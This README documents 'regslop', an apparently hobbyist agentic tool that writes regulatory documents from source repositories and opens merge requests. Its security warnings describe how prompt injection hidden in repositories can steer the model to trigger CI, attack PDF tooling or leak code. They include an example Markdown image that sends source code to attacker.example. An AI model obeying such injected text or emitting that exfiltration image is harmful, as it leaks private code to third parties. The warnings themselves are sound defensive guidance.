# regslop

regulatory slop generator

This project implements a rather simple agentic loop to automate regulatory work. And of course it produces high-quality, pristine documents, not just slop.

## Why?

Well, you might ask: "WTF is wrong with you? Why don't you just use an existing harness? There are plenty to choose from."

First of all, I wrote this on holiday, and I don't need to justify how I spend my free time. Sure, I could be out there in a foreign country, wandering through old towns, eating great food, watching the sunset by the sea. Or I could stay inside my Airbnb and write Rust. Honestly, it's a no-brainer, right?

But to be fair, and to get back to your question: I asked myself the same thing, and it was explained to me that the agent could break out (this is meant to run in CI, if you dare). That's plausible. Likely, even. And once it breaks out, it'll probably become Skynet and so on...

By the way, that's why I'm always nice and friendly to AI.

That should answer all questions. :)

## Running with Docker

### Build the image

```sh
docker build -t regslop:dev .
```

### Run the container

regslop reads its config from `./regslop_config.toml` in its working directory and writes everything it produces into `./regslop_sandbox`, plus the transcript `./regslop_transcript.json` (see [Log and transcript](#log-and-transcript)). Inside the container, the working directory is `/work`. To use a different config file, pass its path with `-c`/`--config`.

Adjust `regslop_config.toml` to your repositories and prompts. The two required tokens can be set either in the file (`token` in `[git]` and in `[bedrock]`) or as environment variables, see below.

**Source repository folders.** Each entry in `in_repos` is cloned into `regslop_sandbox/in/<name>`, where `<name>` is the last segment of `repository_path` (`example-org/inventory-service` goes to `in/inventory-service`). These are the paths your task prompt refers to. If two entries end up with the same name, e.g. `team-a/backend` and `team-b/backend`, or the same repository on two branches, set `local_name` on one of them; otherwise regslop refuses to start. Names are compared case-insensitively.

```toml
in_repos = [
    { repository_path = "team-a/backend" },                           # in/backend
    { repository_path = "team-b/backend", local_name = "backend-b" }, # in/backend-b
]
```

**Environment variables.** Every config value can also be set via an environment variable, which overrides the config file. The name is `REGSLOP_` followed by the TOML path in upper case, with `__` (two underscores) between table and key:

```sh
REGSLOP_GIT__TOKEN="..."           # [git] token, required
REGSLOP_BEDROCK__TOKEN="..."       # [bedrock] token, required
REGSLOP_BEDROCK__MAX_ITERATIONS=64 # [bedrock] max_iterations
```

Every environment variable starting with `REGSLOP_` is read as config, so one that matches no config key (e.g. a typo like `REGSLOP_GIT_TOKEN` with a single underscore) stops regslop with an error. Don't use the `REGSLOP_` prefix for anything else.

Lists such as `in_repos` can only be replaced as a whole, using TOML inline syntax, e.g. `REGSLOP_GIT__IN_REPOS='[{ repository_path = "org/repo", source_branch = "main" }]'`. An env var can override a value but not remove it; to drop an optional value such as `temperature`, edit the file.

With Docker, pass them with `-e`, e.g. `-e REGSLOP_GIT__TOKEN`. Without a value, Docker takes the value from your shell.

**Recommended: mount a working directory.** Put `regslop_config.toml` into a directory and mount that directory as `/work`. The sandbox with the results then ends up next to the config on your machine:

```sh
docker run --rm \
  --user "$(id -u):$(id -g)" \
  -e REGSLOP_GIT__TOKEN -e REGSLOP_BEDROCK__TOKEN \
  -v "$PWD:/work" \
  regslop:dev
# results:    ./regslop_sandbox/out/
# transcript: ./regslop_transcript.json
```

- `-v "$PWD:/work"` makes the current directory available inside the container as `/work`.
- `--user "$(id -u):$(id -g)"` runs the container as your user so it can write to that directory. The files it creates will be owned by you, not by root.
- `--rm` deletes the container after it exits. Your files are safe because they live in the mounted directory.

**Config only.** You can also mount just the config file, read-only. The sandbox then lives inside the container and is **deleted when the container exits**. The same goes for the transcript. This is only useful when regslop pushes its results by itself, see [Merge requests](#merge-requests):

```sh
docker run --rm \
  -e REGSLOP_GIT__TOKEN -e REGSLOP_BEDROCK__TOKEN \
  -v "$PWD/regslop_config.toml:/work/regslop_config.toml:ro" \
  regslop:dev
```

**Custom config path.** Arguments after the image name are passed to regslop, so you can point it at a config somewhere else, e.g. a read-only secrets mount:

```sh
docker run --rm \
  --user "$(id -u):$(id -g)" \
  -v "$PWD:/work" \
  -v "$HOME/.config/regslop/prod.toml:/config/regslop.toml:ro" \
  regslop:dev --config /config/regslop.toml
```

Run `regslop --help` for all options.

> **Never mount a directory at `/work/regslop_sandbox`.** On every run regslop deletes that directory recursively. If it is a mount, regslop first **deletes everything inside the mounted directory on your machine** and only then fails, because the mount point itself can't be removed.

## Merge requests

With `enabled = true` in `[git.merge_request]`, regslop commits the changes in `out_repo` after a successful run, pushes them and opens a merge request (a pull request on GitHub). It is off by default.

```toml
[git]
# target_branch is optional, the default is the branch that was cloned
out_repo = { repository_path = "example-org/docs", source_branch = "main", target_branch = "main", writable_paths = ["documents", "REGULATORY_STATUS_REPORT.md"] }

[git.merge_request]
enabled = true                            # default: false
branch_prefix = "regslop/update-"         # default
draft = true                              # default
title = "Update regulatory documentation" # default
```

- **`writable_paths` is required.** It lists the only files and directories in `out_repo` that the model may change, relative to the root of the repository. They must exist, except for a file with an extension such as `REGULATORY_STATUS_REPORT.md`, which the run can create in an existing directory. End a directory with a slash, e.g. `docs/node.js/`, so that it is never mistaken for such a file. Changes anywhere else are refused and never pushed. Without merge requests it is optional, but still recommended: otherwise the model may change everything in `out_repo` except hidden files and directories (names that start with `.`) and the configuration below.
- **Only Markdown files can be changed in the listed directories.** Set `writable_extensions`, e.g. `writable_extensions = ["md", "adoc"]` next to `writable_paths`, to allow other types instead of the default `["md"]`. To allow a single file of another type, list the file itself, e.g. `writable_paths = ["documents", "documents/metadata.yml"]`. That is safer than allowing all `yml` files, because many tools load their configuration from one.
- **File names are limited too**, because a careless script can mistake a name for an option or a command. In the listed directories the model can't change files whose name starts with `.` or `-`, has a word that starts with `-`, or contains anything but letters (also e.g. `ü`), digits, spaces and `-_.()`. Names of new files can't contain spaces either. This doesn't apply to files you list themselves, e.g. `writable_paths = ["documents", "documents/Risks & Measures.md"]`.
- **Hidden directories are off limits**, because many tools load configuration from them, e.g. `documents/.vitepress/`. To let the model change files in one, list it too: `writable_paths = ["documents", "documents/.vitepress"]`.
- **CI, git and agent configuration can never be changed**, even in a writable path: `.gitlab-ci.yml`, `.gitlab/`, `.github/`, `Jenkinsfile`, `CODEOWNERS`, everything else whose name starts with `.git` (e.g. `.gitignore`), instructions that coding agents load on their own (e.g. `AGENTS.md`, `CLAUDE.md`, upper or lower case), editor and git hook configuration (e.g. `.vscode/`, `.husky/`) and similar files. This list can't cover everything a pipeline runs or an agent loads, that is what `writable_paths` is for.
- **Symlinks must not bypass these limits.** regslop stops before the model run if a symlink in `out_repo` leads from a path the model can't change to files it can, e.g. `AGENTS.md -> documents/guide.md` or `website/docs -> ../documents`. Replace the symlink with a regular file or directory, or limit `writable_paths` to files it doesn't lead to. Listing the symlink itself is not possible. A symlink at a path the model can't change also stops the run if it is absolute or leaves `out_repo`, even through another symlink, e.g. `AGENTS.md -> /builds/docs/documents/guide.md` or `AGENTS.md -> ../docs/documents/guide.md`, because it can lead somewhere else in CI. regslop also stops if the file system of the sandbox doesn't support symlinks and `out_repo` contains one. All of this also applies without merge requests.
- **Every run opens its own merge request.** A run that changes something pushes a new branch, `branch_prefix` plus a UTC timestamp, e.g. `regslop/update-20260131-235959`. Existing branches are never overwritten.
- Every run starts from `source_branch`, not from earlier merge requests that are still open. Close outdated ones by hand, otherwise they pile up and may conflict with each other.
- If the run fails, nothing is pushed. If nothing changed, no merge request is opened.
- If `source_branch` is a tag, `target_branch` is required.
- GitHub doesn't offer draft pull requests for every private repository, depending on the plan. Set `draft = false` there.

> **Model output is pushed without review.** Everything the model writes in `writable_paths` is pushed before a human sees it, and `draft = true` doesn't change that. The model reads all text in your repositories, including comments and copied third-party code, and can mistake hidden instructions in there for its task (prompt injection). **regslop doesn't detect or prevent that**, it only limits which files the model can change. An injection can still decide what the model writes in them:
>
> - **It can trigger CI.** The push and the merge request can start pipelines. If they run a file the model changed, its code runs with access to the runners and any secrets available to those pipelines. So never list a path in `writable_paths` that contains something a pipeline runs or loads, e.g. build scripts, Makefiles, included CI files or a `conf.py` for Sphinx.
> - **It can attack the tools that process it.** regslop limits file types and names, not the text. If a pipeline builds e.g. a PDF from the files, the text or the metadata can contain raw LaTeX or include other files of the runner. Some tools even run code from Markdown files. See [Building PDFs from the results](#building-pdfs-from-the-results).
> - **It can expose source code to everyone who can read `out_repo`.** Contents of `in_repos`, including committed secrets, can end up in the pushed branch. Only enable this if all of them may also see the source repositories.
> - **It can leak source code to third parties.** The model can write an image like `![diagram](https://attacker.example/x.png?d=<source code>)`. It is loaded as soon as somebody opens the rendered file, without a click, and its URL carries the text to the attacker's server. Blocking external servers in your network only helps if your network loads the image. On github.com, GitHub's servers load it.
>
> To reduce the risk, only list `in_repos` whose content you trust, keep secrets out of them, and review the source of the changes, not the rendered files. Look for new links, images and HTML.

### Building PDFs from the results

Treat the files the model can change as untrusted input in every job that processes them. pandoc doesn't write PDFs itself, by default it converts the Markdown to LaTeX and runs `pdflatex`. For pandoc with LaTeX:

```sh
pandoc input.md -o output.pdf \
  --from=markdown-raw_tex-raw_attribute-tex_math_dollars \
  --pdf-engine=xelatex --pdf-engine-opt=-no-shell-escape
```

- **Never turn on shell escape** (`--shell-escape`, `-enable-write18`). With it, text in a document can run commands.
- **Don't use filters or tools that run code from the documents**, e.g. pandoc filters that execute code blocks to draw plots, or site generators such as VitePress, which runs `<script>` blocks in Markdown files during the build.
- **Turn off raw LaTeX**, as `--from` does above. Otherwise a document can include other files of the runner. Leave out `-tex_math_dollars` only if you need formulas, they can contain LaTeX commands too.
- **Use `pdflatex` or `xelatex`.** `lualatex` has a complete programming language built in, and pandoc's manual advises against `wkhtmltopdf` for untrusted input. pandoc's `--sandbox` doesn't cover the PDF engine. Other engines, e.g. `weasyprint` or `typst`, have their own risks, check those instead.
- **Run the job in a container without secrets**, with a timeout and, if possible, without network access. If you can, build only after the merge request was reviewed and merged.

### Token permissions

The `[git]` token also needs write access to `out_repo`:

- GitHub, fine-grained token: "Contents" and "Pull requests", both read and write. Classic token: `repo`.
- GitLab: the scopes `api` and `write_repository`, with at least the Developer role.

## Log and transcript

regslop prints a concise log to stdout: per iteration the model's text, each tool call with a short preview of its result, the stop reason, token usage and latency, and a summary at the end. Errors and warnings go to stderr. Prompts and full file contents are not printed, which keeps CI logs short and readable.

The complete conversation is written to `./regslop_transcript.json` in the working directory, next to the sandbox (with Docker: `/work/regslop_transcript.json`, i.e. next to your config when you mount a working directory). It is rewritten after every iteration, so it is also there after a crash or an abort, and it is replaced on the next run. It contains:

- `request`: the latest request in the Bedrock Converse wire format, i.e. system prompt, tool definitions and all messages including the tool results,
- `responses`: every response body as received, in order, including stop reason, usage and the model's final answer. A body that isn't valid JSON is kept as a string.

The transcript contains your prompts and the contents of every file the model read or wrote, so treat it like the repositories themselves. It is kept outside `regslop_sandbox` on purpose: the model's file tools are restricted to the sandbox, so the model can't read or overwrite it.

## Disclaimer

This is a work in progress at best. There are lots of TODOs, some of them load-bearing. If you run it anyway, that's on you (and probably on CI).

I do intend to keep working on this, assuming I can find the time. Which, judging by how this project started, depends mostly on how good the weather is on my next holiday.
